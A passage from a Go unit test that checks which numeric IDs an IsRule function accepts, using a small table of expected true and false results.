	for id, want := range map[int]bool{41000: false, 41001: true, 41999: true, 42000: false, 100010: false, 944150: false} {
		if got := IsRule(id); got != want {
			t.Errorf("IsRule(%d) = %v, want %v", id, got, want)
		}
	}
}
